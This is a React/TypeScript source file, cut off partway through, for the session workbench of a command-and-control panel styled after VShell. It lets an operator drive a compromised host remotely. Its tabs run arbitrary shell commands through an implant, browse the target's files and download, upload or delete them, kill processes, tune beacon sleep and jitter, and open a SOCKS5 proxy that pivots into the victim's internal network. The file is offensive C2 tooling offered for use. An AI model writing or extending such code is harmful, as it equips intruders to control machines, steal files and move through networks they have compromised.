"use client";

// Session workbench (VShell-style): one live C2 session, five inner tabs.
//   terminal  — continuous command/output stream (green prompt), ↑/↓ history
//               persisted per session, Ctrl+L clears the view
//   files     — remote browser: breadcrumb + back, list/download/upload/
//               delete/rename/mkdir, inline text preview (≤64 KiB)
//   processes — searchable sortable ps table with a double-confirmed kill
//   proxy     — per-session public SOCKS5: pick a port in 1080-1089, start/
//               stop, RFC1929 credentials with copy buttons for Proxifier
// File and process actions are synchronous task round-trips (one beacon
// cycle each, ~5s default sleep) and show a pending state while waiting.

import * as React from "react";
import {
  ArrowLeftIcon,
  ChevronRightIcon,
  CopyIcon,
  DownloadIcon,
  EyeIcon,
  FileIcon,
  FolderIcon,
  FolderPlusIcon,
  PenLineIcon,
  RefreshCwIcon,
  SearchIcon,
  SkullIcon,
  Trash2Icon,
  UploadIcon,
} from "lucide-react";
import { toast } from "sonner";

import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import {
  Dialog,
  DialogContent,
  DialogHeader,
  DialogTitle,
} from "@/components/ui/dialog";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Textarea } from "@/components/ui/textarea";
import {
  Table,
  TableBody,
  TableCell,
  TableHead,
  TableHeader,
  TableRow,
} from "@/components/ui/table";
import { Tabs, TabsContent, TabsList, TabsTrigger } from "@/components/ui/tabs";
import { cn } from "@/lib/utils";
import { api } from "@/lib/api";
import type { C2DirEntry, C2ProcessRow, C2Session, C2Task, C2TunnelInfo } from "@/lib/types";
import { intlLocale, t } from "@/i18n";

const PREVIEW_MAX = 64 * 1024;
const HISTORY_MAX = 100;

function fmtTime(v: number | string | undefined): string {
  if (!v) return "—";
  const d = typeof v === "number" ? new Date(v * 1000) : new Date(v);
  if (Number.isNaN(d.getTime())) return "—";
  return d.toLocaleString(intlLocale, {
    month: "2-digit",
    day: "2-digit",
    hour: "2-digit",
    minute: "2-digit",
  });
}

function fmtSize(n: number): string {
  if (n < 1024) return `${n} B`;
  if (n < 1024 * 1024) return `${(n / 1024).toFixed(1)} KB`;
  if (n < 1024 * 1024 * 1024) return `${(n / 1024 / 1024).toFixed(1)} MB`;
  return `${(n / 1024 / 1024 / 1024).toFixed(1)} GB`;
}

function statusBadge(status: string) {
  const map: Record<string, string> = {
    success: "bg-emerald-500/15 text-emerald-600 dark:text-emerald-400",
    queued: "bg-sky-500/15 text-sky-600 dark:text-sky-400",
    sent: "bg-amber-500/15 text-amber-600 dark:text-amber-400",
    failed: "bg-red-500/15 text-red-600 dark:text-red-400",
    cancelled: "bg-muted text-muted-foreground",
  };
  return (
    <Badge variant="secondary" className={cn("font-mono text-[11px]", map[status])}>
      {status}
    </Badge>
  );
}

export function SessionWorkbench({ session }: { session: C2Session }) {
  // ---- terminal ----
  const [tasks, setTasks] = React.useState<C2Task[]>([]);
  const [command, setCommand] = React.useState("");
  const [sending, setSending] = React.useState(false);
  const [clearedBefore, setClearedBefore] = React.useState<string | null>(null);
  const [histIdx, setHistIdx] = React.useState(-1);
  const historyRef = React.useRef<string[]>([]);
  const scrollRef = React.useRef<HTMLDivElement>(null);
  const histKey = `artex.c2.hist.${session.id}`;

  // ---- intranet tunnel (内网代理 tab) ----
  const [tunnel, setTunnel] = React.useState<C2TunnelInfo | null>(null);
  const [tunnelBusy, setTunnelBusy] = React.useState(false);
  const [portDraft, setPortDraft] = React.useState("0");

  // tunnels live server-side and outlive page reloads — poll the status
  React.useEffect(() => {
    let stopped = false;
    const poll = () =>
      api
        .c2TunnelStatus(session.id)
        .then((r) => {
          if (!stopped) setTunnel(r);
        })
        .catch(() => undefined);
    poll();
    const timer = window.setInterval(poll, 5000);
    return () => {
      stopped = true;
      window.clearInterval(timer);
    };
  }, [session.id]);

  const portSel = Number.parseInt(portDraft, 10) || 0;
  const portChange = !!tunnel && portSel !== 0 && portSel !== tunnel.port;

  const startTunnel = () => {
    if (tunnelBusy) return;
    setTunnelBusy(true);
    api
      .c2TunnelStart(session.id, portSel)
      .then((r) => {
        setTunnel(r);
        toast.success(
          portChange
            ? t("Proxy moved to {addr} — client reattaches in ~10s", { addr: `socks5://${r.socks_addr}` })
            : t("Intranet proxy started: {addr} (client bootstrap sent — ready ~10s)", { addr: `socks5://${r.socks_addr}` }),
        );
      })
      .catch((e) => toast.error(t("Tunnel failed: {error}", { error: (e as Error).message })))
      .finally(() => setTunnelBusy(false));
  };

  const stopTunnel = () => {
    if (tunnelBusy) return;
    setTunnelBusy(true);
    api
      .c2TunnelStop(session.id)
      .then(() => {
        setTunnel(null);
        toast.success(t("Intranet proxy stopped"));
      })
      .catch((e) => toast.error(t("Stop failed: {error}", { error: (e as Error).message })))
      .finally(() => setTunnelBusy(false));
  };

  const copyText = (label: string, value: string) => {
    navigator.clipboard.writeText(value).then(
      () => toast.success(t("Copied: {text}", { text: label })),
      () => toast.error(t("Copy failed")),
    );
  };

  // ---- session info panel (left of the terminal) ----
  const [noteDraft, setNoteDraft] = React.useState(session.note ?? "");
  const [noteSaving, setNoteSaving] = React.useState(false);
  const [sleepDraft, setSleepDraft] = React.useState(String(session.sleepSeconds || 5));
  const [jitterDraft, setJitterDraft] = React.useState(String(session.jitterPercent || 0));
  React.useEffect(() => {
    setNoteDraft(session.note ?? "");
    setSleepDraft(String(session.sleepSeconds || 5));
    setJitterDraft(String(session.jitterPercent || 0));
  }, [session.id, session.note, session.sleepSeconds, session.jitterPercent]);

  const saveNote = () => {
    setNoteSaving(true);
    api
      .c2SessionNote(session.id, noteDraft.trim())
      .then(() => toast.success(t("Note saved")))
      .catch((e) => toast.error(t("Save failed: {error}", { error: (e as Error).message })))
      .finally(() => setNoteSaving(false));
  };

  const saveSleep = () => {
    const sleep = Number.parseInt(sleepDraft, 10);
    const jitter = Number.parseInt(jitterDraft, 10);
    if (!Number.isFinite(sleep) || sleep < 1 || !Number.isFinite(jitter) || jitter < 0 || jitter > 100) {
      toast.error(t("Sleep must be ≥1s and jitter 0-100"));
      return;
    }
    api
      .c2SessionSleep(session.id, sleep, jitter)
      .then(() => toast.success(t("Sleep updated — effective on the next check-in")))
      .catch((e) => toast.error(t("Update failed: {error}", { error: (e as Error).message })));
  };

  // ---- files ----
  const [fpath, setFpath] = React.useState("/");
  const [fpathInput, setFpathInput] = React.useState("/");
  const [fpathPrev, setFpathPrev] = React.useState<string[]>([]);
  const [entries, setEntries] = React.useState<C2DirEntry[] | null>(null);
  const [fBusy, setFBusy] = React.useState(false);
  const uploadRef = React.useRef<HTMLInputElement>(null);
  const [preview, setPreview] = React.useState<{ name: string; text: string } | null>(null);
  const [pBusy, setPBusy] = React.useState(false);

  // ---- processes ----
  const [procs, setProcs] = React.useState<C2ProcessRow[] | null>(null);
  const [prBusy, setPrBusy] = React.useState(false);
  const [pSearch, setPSearch] = React.useState("");
  const [pSort, setPSort] = React.useState<{ key: "pid" | "user"; dir: 1 | -1 }>({ key: "pid", dir: 1 });

  React.useEffect(() => {
    try {
      historyRef.current = JSON.parse(localStorage.getItem(histKey) ?? "[]") as string[];
    } catch {
      historyRef.current = [];
    }
  }, [histKey]);

  const loadTasks = React.useCallback(() => {
    api
      .c2Tasks(session.id, 50)
      .then((r) => setTasks(r.tasks))
      .catch(() => undefined);
  }, [session.id]);

  React.useEffect(() => {
    loadTasks();
    const timer = window.setInterval(loadTasks, 5000);
    return () => window.clearInterval(timer);
  }, [loadTasks]);

  // auto-scroll the terminal stream to the newest output
  React.useEffect(() => {
    const el = scrollRef.current;
    if (el) el.scrollTop = el.scrollHeight;
  }, [tasks]);

  const pushHistory = (cmd: string) => {
    const cur = historyRef.current;
    historyRef.current = [cmd, ...cur.filter((c) => c !== cmd)].slice(0, HISTORY_MAX);
    try {
      localStorage.setItem(histKey, JSON.stringify(historyRef.current));
    } catch {
      /* best-effort */
    }
    setHistIdx(-1);
  };

  const sendCommand = (raw?: string) => {
    const cmd = (raw ?? command).trim();
    if (!cmd || sending) return;
    if (cmd === "clear" || cmd === "cls") {
      setClearedBefore(tasks.length ? tasks[tasks.length - 1].id : "all");
      setCommand("");
      return;
    }
    setSending(true);
    api
      .c2CreateTask({
        session_id: session.id,
        task_type: "exec",
        payload: { command: cmd, timeout_seconds: 90 },
      })
      .then(() => {
        setCommand("");
        pushHistory(cmd);
        loadTasks();
      })
      .catch((e) => toast.error(t("Send failed: {error}", { error: (e as Error).message })))
      .finally(() => setSending(false));
  };

  const onCmdKeyDown = (e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Enter") {
      e.preventDefault();
      sendCommand();
      return;
    }
    if (e.key === "ArrowUp") {
      e.preventDefault();
      const h = historyRef.current;
      if (h.length === 0) return;
      const next = histIdx < 0 ? 0 : Math.min(histIdx + 1, h.length - 1);
      setHistIdx(next);
      setCommand(h[next]);
    } else if (e.key === "ArrowDown") {
      e.preventDefault();
      if (histIdx < 0) return;
      const next = histIdx - 1;
      setHistIdx(next);
      setCommand(next < 0 ? "" : historyRef.current[next]);
    } else if (e.key === "l" && e.ctrlKey) {
      e.preventDefault();
      setClearedBefore(tasks.length ? tasks[tasks.length - 1].id : "all");
    }
  };

  // ---- files ----

  const loadDir = React.useCallback(
    (p: string, remember = true) => {
      setFBusy(true);
      api
        .c2SessionFiles(session.id, p)
        .then((r) => {
          setEntries(r.entries);
          if (remember && fpath && fpath !== (r.path || p)) setFpathPrev((cur) => [...cur, fpath]);
          setFpath(r.path || p);
          setFpathInput(r.path || p);
        })
        .catch((e) => toast.error(t("Listing failed: {error}", { error: (e as Error).message })))
        .finally(() => setFBusy(false));
    },
    [session.id, fpath],
  );

  const goBack = () => {
    setFpathPrev((cur) => {
      if (cur.length === 0) return cur;
      const prev = cur[cur.length - 1];
      // replace-without-remember: loadDir would push fpath again
      setFBusy(true);
      api
        .c2SessionFiles(session.id, prev)
        .then((r) => {
          setEntries(r.entries);
          setFpath(r.path || prev);
          setFpathInput(r.path || prev);
        })
        .catch((e) => toast.error(t("Listing failed: {error}", { error: (e as Error).message })))
        .finally(() => setFBusy(false));
      return cur.slice(0, -1);
    });
  };

  const openPreview = (e: C2DirEntry) => {
    if (e.dir || e.size > PREVIEW_MAX) {
      toast.error(t("Preview is for text files up to 64 KiB"));
      return;
    }
    const full = fpath.replace(/\/$/, "") + "/" + e.name;
    setPBusy(true);
    api
      .c2SessionReadFile(session.id, full)
      .then((text) => setPreview({ name: e.name, text }))
      .catch((err) => toast.error(t("Preview failed: {error}", { error: (err as Error).message })))
      .finally(() => setPBusy(false));
  };

  const downloadFile = (name: string) => {
    const full = fpath.replace(/\/$/, "") + "/" + name;
    setFBusy(true);
    api
      .c2SessionDownload(session.id, full)
      .catch((e) => toast.error(t("Download failed: {error}", { error: (e as Error).message })))
      .finally(() => setFBusy(false));
  };

  const deleteFile = (e: C2DirEntry) => {
    if (e.dir) {
      toast.error(t("Directory deletion is not supported (single files only)"));
      return;
    }
    if (!window.confirm(t('Delete file "{name}" on the target?', { name: e.name }))) return;
    const full = fpath.replace(/\/$/, "") + "/" + e.name;
    setFBusy(true);
    api
      .c2SessionDeleteFile(session.id, full)
      .then(() => {
        toast.success(t("Deleted"));
        loadDir(fpath, false);
      })
      .catch((err) => toast.error(t("Delete failed: {error}", { error: (err as Error).message })))
      .finally(() => setFBusy(false));
  };

  const renameFile = (e: C2DirEntry) => {
    const next = window.prompt(t('Rename "{name}" to:', { name: e.name }), e.name);
    if (!next || next === e.name) return;
    const from = fpath.replace(/\/$/, "") + "/" + e.name;
    const to = fpath.replace(/\/$/, "") + "/" + next;
    setFBusy(true);
    api
      .c2CreateTask({
        session_id: session.id,
        task_type: "exec",
        payload: { command: `mv -- ${JSON.stringify(from)} ${JSON.stringify(to)}`, timeout_seconds: 60 },
      })
      .then(() => {
        toast.success(t("Rename queued"));
        window.setTimeout(() => loadDir(fpath, false), 6000);
      })
      .catch((err) => toast.error(t("Rename failed: {error}", { error: (err as Error).message })))
      .finally(() => setFBusy(false));
  };

  const mkdir = () => {
    const name = window.prompt(t("New directory name:"));
    if (!name || !name.trim()) return;
    const full = fpath.replace(/\/$/, "") + "/" + name.trim();
    setFBusy(true);
    api
      .c2CreateTask({
        session_id: session.id,
        task_type: "exec",
        payload: { command: `mkdir -p -- ${JSON.stringify(full)}`, timeout_seconds: 60 },
      })
      .then(() => {
        toast.success(t("Directory creation queued"));
        window.setTimeout(() => loadDir(fpath, false), 6000);
      })
      .catch((err) => toast.error(t("Failed: {error}", { error: (err as Error).message })))
      .finally(() => setFBusy(false));
  };

  const doUpload = (files: FileList | null) => {
    const f = files?.[0];
    if (!f) return;
    if (f.size > 512 * 1024) {
      toast.error(t("File exceeds 512 KiB (use larger-file tooling for big transfers)"));
      if (uploadRef.current) uploadRef.current.value = "";
      return;
    }
    const reader = new FileReader();
    reader.onload = () => {
      const b64 = (reader.result as string).split(",")[1] ?? "";
      const target = fpath.replace(/\/$/, "") + "/" + f.name;
      setFBusy(true);
      api
        .c2SessionUpload(session.id, target, b64)
        .then(() => {
          toast.success(t("Uploaded {name}", { name: f.name }));
          loadDir(fpath, false);
        })
        .catch((e) => toast.error(t("Upload failed: {error}", { error: (e as Error).message })))
        .finally(() => setFBusy(false));
    };
    reader.readAsDataURL(f);
    if (uploadRef.current) uploadRef.current.value = "";
  };

  const crumbs = React.useMemo(() => {
    const parts = fpath.split("/").filter(Boolean);
    const acc = [{ name: "/", path: "/" }];
    let cur = "";
    for (const p of parts) {
      cur += "/" + p;
      acc.push({ name: p, path: cur });
    }
    return acc;
  }, [fpath]);

  const dirEntries = React.useMemo(
    () => (entries ?? []).slice().sort((a, b) => (a.dir === b.dir ? a.name.localeCompare(b.name) : a.dir ? -1 : 1)),
    [entries],
  );

  // ---- processes ----

  const loadProcs = React.useCallback(() => {
    setPrBusy(true);
    api
      .c2SessionProcesses(session.id)
      .then((r) => setProcs(r.processes))
      .catch((e) => toast.error(t("Process list failed: {error}", { error: (e as Error).message })))
      .finally(() => setPrBusy(false));
  }, [session.id]);

  const filteredProcs = React.useMemo(() => {
    const q = pSearch.trim().toLowerCase();
    return (procs ?? [])
      .filter((p) => !q || p.cmd.toLowerCase().includes(q) || p.user.toLowerCase().includes(q) || String(p.pid) === q)
      .slice()
      .sort((a, b) => {
        if (pSort.key === "pid") return (Number(a.pid) - Number(b.pid)) * pSort.dir;
        return a.user.localeCompare(b.user) * pSort.dir;
      });
  }, [procs, pSearch, pSort]);

  const killProcess = (p: C2ProcessRow) => {
    const pid = Number(p.pid);
    if (!Number.isFinite(pid) || pid <= 0) return;
    // double confirmation (C2-①): the backend additionally demands confirm=true
    if (!window.confirm(t('Kill process {pid} ({cmd})?', { pid: p.pid, cmd: p.cmd.slice(0, 60) }))) return;
    if (!window.confirm(t("This is irreversible. Kill process {pid} anyway?", { pid: p.pid }))) return;
    api
      .c2CreateTask({
        session_id: session.id,
        task_type: "kill_proc",
        payload: { pid },
        confirm: true,
      })
      .then(() => toast.success(t("Kill task queued")))
      .catch((e) => toast.error(t("Kill failed: {error}", { error: (e as Error).message })));
  };

  const clearedIdx = React.useMemo(() => {
    if (!clearedBefore) return -1;
    return tasks.findIndex((x) => x.id === clearedBefore);
  }, [clearedBefore, tasks]);
  const visibleTasks = clearedIdx >= 0 ? tasks.slice(clearedIdx + 1) : tasks;
  const prompt = `${session.username ?? "?"}@${session.hostname ?? "?"}$`;

  return (
    <div className="flex h-full min-h-0 flex-col">
      {/* ---- session info header (same box as the tabs, red-team style) ---- */}
      <div className="flex flex-wrap items-center gap-x-4 gap-y-1.5 border-b px-3 py-2">
        <span className="flex items-center gap-1.5 font-mono text-sm font-medium">
          <span className={cn("size-1.5 rounded-full", session.status === "active" ? "bg-emerald-500" : "bg-red-500")} />
          {session.displayId ? <span className="text-muted-foreground">#{session.displayId}</span> : null}
          {session.username}@{session.hostname}
        </span>
        {statusBadge(session.status)}
        {session.isAdmin && <span className="text-xs text-amber-600">admin</span>}
        <span className="text-muted-foreground font-mono text-[11px]">
          {session.os}/{session.arch}
        </span>
        <span className="text-muted-foreground font-mono text-[11px]">{session.internalIp}</span>
        {session.externalIp && session.externalIp !== session.internalIp && (
          <span className="text-muted-foreground font-mono text-[11px]">→ {session.externalIp}</span>
        )}
        <span className="text-muted-foreground font-mono text-[11px]">PID {session.pid || "—"}</span>
        <span className="text-muted-foreground font-mono text-[11px]">{fmtTime(session.lastCheckIn)}</span>
        {tunnel && (
          <span className="ml-auto font-mono text-[11px] text-emerald-600" title={t("Intranet proxy is live — see the proxy tab")}>
            socks5://{tunnel.socks_addr}
          </span>
        )}
      </div>

      <Tabs defaultValue="terminal" className="flex h-full min-h-0 flex-1 flex-col gap-2 overflow-hidden px-3 pb-3">
        <TabsList className="w-fit">
          <TabsTrigger value="detail">{t("Details")}</TabsTrigger>
          <TabsTrigger value="terminal">{t("Terminal")}</TabsTrigger>
          <TabsTrigger value="files" onClick={() => entries === null && !fBusy && loadDir(fpath, false)}>
            {t("Files")}
          </TabsTrigger>
          <TabsTrigger value="processes" onClick={() => procs === null && !prBusy && loadProcs()}>
            {t("Processes")}
          </TabsTrigger>
          <TabsTrigger value="proxy">{t("Intranet proxy")}</TabsTrigger>
        </TabsList>

        {/* ---- detail: VShell-style field table ---- */}
        <TabsContent value="detail" className="mt-0 min-h-0 flex-1 overflow-y-auto p-4">
          <table className="w-full max-w-3xl text-xs">
            <tbody>
              {[
                [t("Status"), null],
                [t("Session ID"), session.displayId ? `#${session.displayId}` : "—"],
                [t("Host"), session.hostname],
                [t("User"), session.username + (session.isAdmin ? " (admin)" : "")],
                [t("Address"), session.externalIp || "—"],
                [t("Internal IP"), session.internalIp || "—"],
                [t("OS"), `${session.os} / ${session.arch}`],
                ["PID", String(session.pid || "—")],
                [t("First Seen"), fmtTime(session.firstSeenAt)],
                [t("Last activity"), fmtTime(session.lastCheckIn)],
                [t("Beacon interval"), `${session.sleepSeconds || 5}s / ${session.jitterPercent || 0}%`],
                [t("Implant UUID"), session.implantUuid],
                [t("Listener"), session.listenerId],
                [t("User Agent"), session.userAgent || "—"],
              ].map(([label, value]) => (
                <tr key={String(label)} className="border-b last:border-0">
                  <td className="text-muted-foreground w-40 py-2 pr-4 align-top whitespace-nowrap">{label}</td>
                  <td className="py-2 font-mono">
                    {label === t("Status") ? (
                      statusBadge(session.status)
                    ) : label === t("Session ID") ? (
                      <span className="font-medium text-sky-600 dark:text-sky-400">{value}</span>
                    ) : label === t("Host") ? (
                      <span className="font-medium text-sky-600 dark:text-sky-400">{value}</span>
                    ) : (
                      <span className="break-all">{value}</span>
                    )}
                  </td>
                </tr>
              ))}
            </tbody>
          </table>

          <div className="mt-4 flex max-w-3xl flex-col gap-4">
            <div className="space-y-1.5">
              <Label className="text-xs">{t("Main business note")}</Label>
              <Textarea
                value={noteDraft}
                onChange={(e) => setNoteDraft(e.target.value)}
                placeholder={t("What this target mainly runs — e.g. order API, admin panel, CI runner")}
                className="min-h-20 text-xs"
              />
              <div className="flex justify-end">
                <Button size="sm" variant="outline" onClick={saveNote} disabled={noteSaving}>
                  {noteSaving ? t("Saving…") : t("Save note")}
                </Button>
              </div>
            </div>
            <div className="space-y-1.5">
              <Label className="text-xs">{t("Beacon interval (HTTP sessions)")}</Label>
              <div className="flex items-end gap-2">
                <div className="w-28">
                  <Label className="text-muted-foreground text-[11px]">{t("Sleep (s)")}</Label>
                  <Input type="text" inputMode="numeric" value={sleepDraft} onChange={(e) => setSleepDraft(e.target.value)} />
                </div>
                <div className="w-28">
                  <Label className="text-muted-foreground text-[11px]">{t("Jitter (%)")}</Label>
                  <Input type="text" inputMode="numeric" value={jitterDraft} onChange={(e) => setJitterDraft(e.target.value)} />
                </div>
                <Button size="sm" variant="outline" onClick={saveSleep}>
                  {t("Apply")}
                </Button>
              </div>
            </div>
          </div>
        </TabsContent>

        {/* ---- terminal: continuous stream ---- */}
        <TabsContent value="terminal" className="mt-0 flex min-h-0 flex-1 flex-col">
          <div
            ref={scrollRef}
            className="bg-muted/40 min-h-0 flex-1 overflow-y-auto rounded border p-3 font-mono text-xs leading-relaxed"
          >
            {visibleTasks.length === 0 && (
              <div className="text-muted-foreground p-6 text-center">{t("No tasks yet — type a command below")}</div>
            )}
            {visibleTasks.map((task) => (
              <div key={task.id} className="mb-2">
                <div className="flex items-start gap-2">
                  <span className="shrink-0 font-medium text-emerald-600 dark:text-emerald-400">{prompt}</span>
                  <span className="min-w-0 flex-1 break-all whitespace-pre-wrap">
                    {String(task.payload?.command ?? task.taskType)}
                  </span>
                  <span className="flex shrink-0 items-center gap-1.5">
                    {task.taskType === "download" && task.status === "success" && (
                      <a
                        href={`/api/c2/tasks/${encodeURIComponent(task.id)}/download`}
                        target="_blank"
                        rel="noreferrer"
                        className="text-muted-foreground hover:text-foreground"
                        title={t("Download")}
                      >
                        <DownloadIcon className="size-3.5" />
                      </a>
                    )}
                    {statusBadge(task.status)}
                  </span>
                </div>
                {(task.resultText || task.error) && (
                  <pre className="mt-1 ml-4 max-h-72 overflow-auto rounded bg-transparent p-1 whitespace-pre-wrap">
                    {task.error || task.resultText}
                  </pre>
                )}
                <div className="text-muted-foreground mt-0.5 ml-4 text-[10px]">
                  {fmtTime(task.createdAt)}
                  {task.durationMs ? ` · ${task.durationMs}ms` : ""}
                </div>
              </div>
            ))}
          </div>
          <div className="mt-2 flex items-center gap-2">
            <span className="shrink-0 font-mono text-xs font-medium text-emerald-600 dark:text-emerald-400">
              {prompt}
            </span>
            <Input
              value={command}
              onChange={(e) => setCommand(e.target.value)}
              onKeyDown={onCmdKeyDown}
              placeholder={t("Command… (↑/↓ history · Ctrl+L clear)")}
              className="font-mono text-xs"
              spellCheck={false}
              autoFocus
            />
            <Button size="sm" onClick={() => sendCommand()} disabled={!command.trim() || sending}>
              {sending ? t("Sending…") : t("Run")}
            </Button>
          </div>
        </TabsContent>

        {/* ---- files ---- */}
        <TabsContent value="files" className="mt-0 flex min-h-0 flex-1 flex-col gap-2">
          <div className="flex flex-wrap items-center gap-2">
            <Button variant="outline" size="sm" className="h-8" onClick={goBack} disabled={fpathPrev.length === 0 || fBusy}>
              <ArrowLeftIcon className="size-3.5" /> {t("Back")}
            </Button>
            <div className="flex min-w-0 flex-1 items-center gap-1 text-sm">
              {crumbs.map((c, i) => (
                <React.Fragment key={c.path}>
                  {i > 0 && <ChevronRightIcon className="text-muted-foreground size-3 shrink-0" />}
                  <button
                    type="button"
                    onClick={() => loadDir(c.path)}
                    className={cn(
                      "max-w-[140px] truncate rounded px-1 py-0.5 hover:bg-accent font-mono text-xs",
                      i === crumbs.length - 1 ? "text-foreground font-medium" : "text-muted-foreground",
                    )}
                  >
                    {c.name}
                  </button>
                </React.Fragment>
              ))}
            </div>
            <Input
              value={fpathInput}
              onChange={(e) => setFpathInput(e.target.value)}
              onKeyDown={(e) => e.key === "Enter" && loadDir(fpathInput)}
              className="h-8 w-56 font-mono text-xs"
              spellCheck={false}
            />
            <Button variant="outline" size="sm" className="h-8" onClick={() => loadDir(fpath, false)} disabled={fBusy}>
              <RefreshCwIcon className={cn("size-3.5", fBusy && "animate-spin")} /> {t("Refresh")}
            </Button>
            <Button variant="outline" size="sm" className="h-8" onClick={mkdir} disabled={fBusy}>
              <FolderPlusIcon className="size-3.5" /> {t("New folder")}
            </Button>
            <Button variant="outline" size="sm" className="h-8" onClick={() => uploadRef.current?.click()} disabled={fBusy}>
              <UploadIcon className="size-3.5" /> {t("Upload")}
            </Button>
            <input ref={uploadRef} type="file" className="hidden" onChange={(e) => doUpload(e.target.files)} />
          </div>
          {fBusy && (
            <div className="text-muted-foreground animate-pulse px-1 text-xs">
              {t("Waiting for the target to answer (one beacon cycle, ~5s)…")}
            </div>
          )}
          <div className="min-h-0 flex-1 overflow-y-auto rounded border">
            <Table>
              <TableHeader>
                <TableRow>
                  <TableHead>{t("Name")}</TableHead>
                  <TableHead className="w-24 text-right">{t("Size")}</TableHead>
                  <TableHead className="w-36">{t("Modified")}</TableHead>
                  <TableHead className="w-32 text-right">{t("Actions")}</TableHead>
                </TableRow>
              </TableHeader>
              <TableBody>
                {entries === null && !fBusy && (
                  <TableRow>
                    <TableCell colSpan={4} className="text-muted-foreground py-8 text-center text-sm">
                      {t("Open a directory to list the target's files")}
                    </TableCell>
                  </TableRow>
                )}
                {dirEntries.length === 0 && entries !== null && !fBusy && (
                  <TableRow>
                    <TableCell colSpan={4} className="text-muted-foreground py-8 text-center text-sm">
                      {t("Empty directory")}
                    </TableCell>
                  </TableRow>
                )}
                {dirEntries.map((e) => (
                  <TableRow key={e.name}>
                    <TableCell>
                      <button
                        type="button"
                        onClick={() => (e.dir ? loadDir(fpath.replace(/\/$/, "") + "/" + e.name) : openPreview(e))}
                        className="flex items-center gap-2 text-left hover:underline"
                      >
                        {e.dir ? (
                          <FolderIcon className="size-4 shrink-0 text-blue-500" />
                        ) : (
                          <FileIcon className="text-muted-foreground size-4 shrink-0" />
                        )}
                        <span className="truncate font-mono text-sm">{e.name}</span>
                      </button>
                    </TableCell>
                    <TableCell className="text-muted-foreground text-right font-mono text-xs">
                      {e.dir ? "—" : fmtSize(e.size)}
                    </TableCell>
                    <TableCell className="text-muted-foreground text-xs">{fmtTime(e.mtime)}</TableCell>
                    <TableCell>
                      <div className="flex items-center justify-end gap-1">
                        {!e.dir && (
                          <>
                            <Button
                              variant="ghost"
                              size="icon"
                              className="size-7"
                              title={t("Preview")}
                              disabled={fBusy || pBusy}
                              onClick={() => openPreview(e)}
                            >
                              <EyeIcon className="size-3.5" />
                            </Button>
                            <Button
                              variant="ghost"
                              size="icon"
                              className="size-7"
                              title={t("Download")}
                              disabled={fBusy}
                              onClick={() => downloadFile(e.name)}
                            >
                              <DownloadIcon className="size-3.5" />
                            </Button>
                            <Button
                              variant="ghost"
                              size="icon"
                              className="size-7"
                              title={t("Rename")}
                              disabled={fBusy}
                              onClick={() => renameFile(e)}
                            >
                              <PenLineIcon className="size-3.5" />
                            </Button>
                          </>
                        )}
                        <Button
                          variant="ghost"
                          size="icon"
                          className="text-destructive size-7"
                          title={t("Delete")}
                          disabled={fBusy}
                          onClick={() => deleteFile(e)}
                        >
                          <Trash2Icon className="size-3.5" />
                        </Button>
                      </div>
                    </TableCell>
                  </TableRow>
                ))}
              </TableBody>
            </Table>
          </div>
          <p className="text-muted-foreground text-[11px]">
            {t("Click a file to preview (≤64 KiB text). Rename/new-folder go through one exec round-trip each.")}
          </p>
        </TabsContent>

        {/* ---- processes ---- */}
        <TabsContent value="processes" className="mt-0 flex min-h-0 flex-1 flex-col gap-2">
          <div className="flex items-center gap-2">
            <div className="relative min-w-0 flex-1 max-w-xs">
              <SearchIcon className="text-muted-foreground absolute top-1/2 left-2 size-3.5 -translate-y-1/2" />
              <Input
                value={pSearch}
                onChange={(e) => setPSearch(e.target.value)}
                placeholder={t("Search user / pid / command…")}
                className="h-8 pl-7 text-xs"
              />
            </div>
            <p className="text-muted-foreground text-xs">
              {procs ? `${filteredProcs.length}/${procs.length} ${t("processes")}` : ""}
            </p>
            <div className="flex-1" />
            <Button
              variant="outline"
              size="sm"
              className="h-8"
              onClick={() => setPSort((s) => ({ key: "pid", dir: s.key === "pid" ? (s.dir === 1 ? -1 : 1) : 1 }))}
              title={t("Sort by PID")}
            >
              PID {pSort.key === "pid" ? (pSort.dir === 1 ? "↑" : "↓") : ""}
            </Button>
            <Button
              variant="outline"
              size="sm"
              className="h-8"
              onClick={() => setPSort((s) => ({ key: "user", dir: s.key === "user" ? (s.dir === 1 ? -1 : 1) : 1 }))}
              title={t("Sort by user")}
            >
              {t("User")} {pSort.key === "user" ? (pSort.dir === 1 ? "↑" : "↓") : ""}
            </Button>
            <Button variant="outline" size="sm" className="h-8" onClick={loadProcs} disabled={prBusy}>
              <RefreshCwIcon className={cn("size-3.5", prBusy && "animate-spin")} /> {t("Refresh")}
            </Button>
          </div>
          <div className="min-h-0 flex-1 overflow-y-auto rounded border">
            <Table>
              <TableHeader>
                <TableRow>
                  <TableHead className="w-32">{t("User")}</TableHead>
                  <TableHead className="w-20">{t("PID")}</TableHead>
                  <TableHead className="w-32">{t("Started")}</TableHead>
                  <TableHead>{t("Command")}</TableHead>
                  <TableHead className="w-20 text-right">{t("Actions")}</TableHead>
                </TableRow>
              </TableHeader>
              <TableBody>
                {procs === null && (
                  <TableRow>
                    <TableCell colSpan={5} className="text-muted-foreground py-8 text-center text-sm">
                      {prBusy
                        ? t("Waiting for the target to answer (one beacon cycle, ~5s)…")
                        : t("Click Refresh to list the target's processes")}
                    </TableCell>
                  </TableRow>
                )}
                {filteredProcs.map((p, i) => (
                  <TableRow key={`${p.pid}-${i}`}>
                    <TableCell className="font-mono text-xs">{p.user}</TableCell>
                    <TableCell className="font-mono text-xs">{p.pid}</TableCell>
                    <TableCell className="text-muted-foreground font-mono text-xs">{p.time}</TableCell>
                    <TableCell className="font-mono text-xs break-all">{p.cmd}</TableCell>
                    <TableCell>
                      <div className="flex justify-end">
                        <Button
                          variant="ghost"
                          size="icon"
                          className="text-destructive size-7"
                          title={t("Kill process (double confirm)")}
                          onClick={() => killProcess(p)}
                        >
                          <SkullIcon className="size-3.5" />
                        </Button>
                      </div>
                    </TableCell>
                  </TableRow>
                ))}
              </TableBody>
            </Table>
          </div>
        </TabsContent>

        {/* ---- intranet proxy: public SOCKS5 per session (port + creds) ---- */}
        <TabsContent value="proxy" className="mt-0 min-h-0 flex-1 overflow-y-auto p-4">
          <div className="max-w-3xl space-y-4">
            <div className="flex flex-wrap items-end gap-2">
              <div className="w-48 space-y-1">
                <Label className="text-muted-foreground text-[11px]">{t("SOCKS5 port (1080-1089)")}</Label>
                <select
                  value={portDraft}
                  onChange={(e) => setPortDraft(e.target.value)}
                  disabled={tunnelBusy}
